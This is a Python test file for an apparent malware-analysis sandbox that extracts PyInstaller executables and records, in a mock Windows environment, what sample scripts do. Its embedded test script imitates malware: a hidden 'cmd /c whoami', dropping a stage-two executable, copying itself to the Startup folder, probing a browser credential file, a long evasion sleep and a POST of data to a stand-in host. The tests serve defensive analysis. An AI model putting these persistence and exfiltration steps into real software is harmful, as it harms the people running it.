"""PyInstaller programs in Dynamic: they find what they expect when they start (sys._MEIPASS with the files bundled
in the executable, their modules, a drive C:, the registry), and what they do with it is recorded, not done."""

from __future__ import annotations

import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent))
from test_dynamic_scripts import env  # noqa: F401 - the fixture
from test_dynamic_winmock import _run, _sample, wm  # noqa: F401

from docutracex.dynamic import runs
from docutracex.parsers import pyinstaller

HERE = "%d.%d" % sys.version_info[:2]
SAMPLE = "windows-pe/sample_pyinstaller_meipass.exe"


def test_bundled_files_are_extracted(tmp_path: Path) -> None:
    exe = tmp_path / "s.exe"
    exe.write_bytes(_sample(SAMPLE))
    r = pyinstaller.extract(exe, tmp_path / "out")
    assert [(b["name"], b["program"]) for b in r["bundled"]] == [("factura_2026-0187.txt", False), ("datos/agente.exe", True)]
    assert r["runtime_files"] == 2                                  # VCRUNTIME140.dll and _socket.pyd: every program has them
    f = next(x for x in r["findings"] if x["rule"] == "pyinstaller_bundled_files")
    assert f["severity"] == "medium" and "datos/agente.exe" in f["detail"]
    got = {n: Path(p).read_bytes() for p, n in r["_files"]}
    assert b"inert DocuTraceX bundled agent" in got["DATA/datos/agente.exe"]
    for n in ("python312.dll", "api-ms-win-core-file-l1-1-0.dll", "_ctypes.pyd", "base_library.zip", "tcl8/8.6/x.tm",
              "certifi/cacert.pem", "requests-2.32.0.dist-info/METADATA", "libcrypto-3.dll", "libssl.so.3", "python3.12/lib-dynload/_ssl.cpython-312-x86_64-linux-gnu.so", "pywin32_system32/pywintypes312.dll"):
        assert pyinstaller.runtime_file(n), n
    for n in ("agente.exe", "carga.dll", "config.json", "datos/x.bin", "payload.cp312-win_amd64.pyd", "python.ps1", "libagente.so"):
        assert not pyinstaller.runtime_file(n), n


def test_names_stay_inside(tmp_path: Path) -> None:
    import struct
    data, toc, body = b"inert", b"", b""
    for name in (b"..\\..\\fuera.txt", b"C:\\abs.txt", b"/etc/x.txt"):
        toc += struct.pack(">IIIIB", 18 + len(name), len(body), 5, 5, 0) + b"x" + name
        body += data
    blob = b"MZ" + b"\0" * 200 + body + toc + pyinstaller.MAGIC + struct.pack(">IIII", len(body) + len(toc) + 88, len(body), len(toc), 312) \
        + b"python312.dll".ljust(64, b"\0")
    exe = tmp_path / "in" / "s.exe"
    exe.parent.mkdir()
    exe.write_bytes(blob)
    out = tmp_path / "in" / "out"
    r = pyinstaller.extract(exe, out)
    assert len(r["bundled"]) == 3 and all(out in Path(p).parents for p, _n in r["_files"])
    assert not list(tmp_path.glob("fuera*"))


def test_program_that_lives_off_its_bundled_files(wm) -> None:  # noqa: F811
    exe = _sample(SAMPLE)
    if runs.pyinstaller_parts(exe, "x.exe")["version"] != HERE:
        pytest.skip(f"the sample is bytecode of another Python than {HERE}")
    m = wm / "images" / "dtx-sandbox-1.json"
    info = json.loads(m.read_text())
    info["tools"]["Python"] = HERE
    m.write_text(json.dumps(info))
    r, t = _run(wm, exe, "sincronizador.exe")
    assert not [e for e in t["errors"] if "MEIPASS" in e["message"]], t["errors"]
    assert "the 2 file(s) bundled in it (sys._MEIPASS)" in r["warnings"][0] and "1 of its own module" in r["warnings"][0]
    dest = r"C:\Users\user\AppData\Roaming\Sincronizador\agente.exe"
    procs = [p["command_line"] for p in t["processes"]]
    assert procs[0].endswith(r"\_MEI38562\factura_2026-0187.txt") and procs[1] == f"{dest} /silent"
    assert any(f["op"] == "file_write" and f["path"] == dest for f in t["files"])
    reg = next(x for x in t["registry"] if x["op"] == "reg_write_value")
    assert reg["path"].endswith(r"CurrentVersion\Run\Sincronizador") and reg["data"] == dest
    assert any(h["cat"] == "persistence" for h in t["highlights"])
    assert any(n["url"] == "http://cdn-update.example.net/registro?id=2026-0187" for n in t["network"])
    assert any(b"inert DocuTraceX bundled agent" in p.read_bytes() for p in (wm / "t" / "dumps").iterdir())
    assert not [c for c in t.get("companions") or [] if "dtx" in c["name"]]
    # no network: urlopen fails as it would, and the trace says where the script stopped
    assert any("no network" in e["message"] and "in main" in e["message"] for e in t["errors"])


SCRIPT = r'''
import os, sys, subprocess, shutil, tempfile, time, platform, winreg, pathlib, threading, multiprocessing
assert (sys.platform, os.name, platform.system()) == ("win32", "nt", "Windows")
assert os.path.dirname(r"C:\a\b.exe") == r"C:\a" and os.path.basename("/x/y") == "y"
t = tempfile.gettempdir()
p = os.path.join(t, "update.exe")
with open(p, "wb") as f:
    f.write(b"MZ stage two")
assert os.path.getsize(p) == 12 and open(p.upper(), "rb").read(2) == b"MZ"
assert subprocess.check_output(["cmd", "/c", "whoami"], creationflags=subprocess.CREATE_NO_WINDOW, text=True) == ""
assert subprocess.Popen([p], stdout=subprocess.PIPE).communicate()[0] == b""
shutil.copy(sys.executable, os.path.join(os.environ["APPDATA"], r"Microsoft\Windows\Start Menu\Programs\Startup", "svc.exe"))
with tempfile.NamedTemporaryFile("w", suffix=".bat", delete=False) as f:
    f.write("@echo off\n")
os.startfile(f.name)
pathlib.Path(t, "nota.txt").write_text("hola")
assert pathlib.Path(t, "nota.txt").read_text() == "hola"
os.remove(p)
assert not os.path.exists(p)
os.path.exists(os.path.expandvars(r"%LOCALAPPDATA%\Navegador\Local State"))
t0 = time.time()
time.sleep(300)
assert time.time() - t0 >= 300
import win32api
win32api.SetFileAttributes(p, 2)
h = multiprocessing.Process(target=lambda: open(r"C:\Users\Public\hilo.txt", "w").write("x"))
h.start(); h.join()
import http.client
try:
    http.client.HTTPSConnection("api.example").request("POST", "/x", b"datos")
except OSError:
    pass
threading.Thread(target=lambda: (time.sleep(1), open("tarde.txt", "w").write("x"))).start()
raise ValueError("fin")
'''


def _pythons() -> list[str]:
    root = os.environ.get("DTX_TEST_PYROOT")
    more = [str(p / "bin" / "python3") for p in sorted(Path(root).iterdir())] if root else []
    return [sys.executable, *[p for p in more if Path(p).is_file() and "2.7" not in p]]


@pytest.mark.skipif(sys.platform == "win32", reason="winmock runs in the Linux sandbox")
def test_the_windows_a_script_finds(tmp_path: Path) -> None:
    """On this Python and, with DTX_TEST_PYROOT, on each CPython of the image."""
    for i, py in enumerate(_pythons()):
        w = tmp_path / str(i)
        (w / "out").mkdir(parents=True)
        (w / "s.py").write_text(SCRIPT)
        r = subprocess.run([py, "-I", str(runs.WINMOCK), "py", "s.py", "out"], cwd=w, capture_output=True, text=True, timeout=120)
        assert "error: ValueError: fin (s.py, line" in r.stdout, (py, r.stdout[-600:], r.stderr[-900:])
        d = json.loads((w / "out" / "events.json").read_text())
        ev = {(e["api"], str(e["args"][0]) if e["args"] else "") for e in d["events"]}
        tmp = r"C:\Users\user\AppData\Local\Temp"
        assert ("open/write", tmp + r"\nota.txt") in ev and ("os.remove", tmp + r"\update.exe") in ev
        assert ("os.path.exists", r"C:\Users\user\AppData\Local\Navegador\Local State") in ev
        assert ("win32api.SetFileAttributes", tmp + r"\update.exe") in ev and ("time.sleep", "300 s") in ev
        assert ("open/write", r"C:\Users\Public\hilo.txt") in ev and ("open/write", "tarde.txt") in ev
        assert ("http.client.request", "POST") in ev and ("subprocess", "cmd /c whoami") in ev
        copy = next(e for e in d["events"] if e["api"] == "open/write" and e["args"][0].endswith("svc.exe"))
        assert copy["args"][1] == "a copy of itself"
        kept = {f["origin"].rsplit("\\", 1)[-1] for f in d["files"]}
        assert "update.exe" in kept and "svc.exe" not in kept


@pytest.mark.skipif(sys.platform == "win32", reason="winmock runs in the Linux sandbox")
def test_what_was_seen_survives_a_script_that_never_ends(tmp_path: Path) -> None:
    (tmp_path / "out").mkdir()
    (tmp_path / "s.py").write_text("import os\nos.system('calc.exe')\nwhile True:\n    pass\n")
    p = subprocess.Popen([sys.executable, "-I", str(runs.WINMOCK), "py", "s.py", "out"], cwd=tmp_path, stdout=subprocess.DEVNULL)
    try:
        with pytest.raises(subprocess.TimeoutExpired):
            p.wait(8)
    finally:
        p.kill()
        p.wait()
    assert json.loads((tmp_path / "out" / "events.json").read_text())["events"][0]["api"] == "os.system"
